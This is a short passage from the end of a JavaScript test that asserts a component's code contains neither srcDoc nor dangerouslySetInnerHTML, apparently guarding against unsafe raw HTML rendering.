  assert.ok(!/srcDoc|dangerouslySetInnerHTML/.test(component));
});
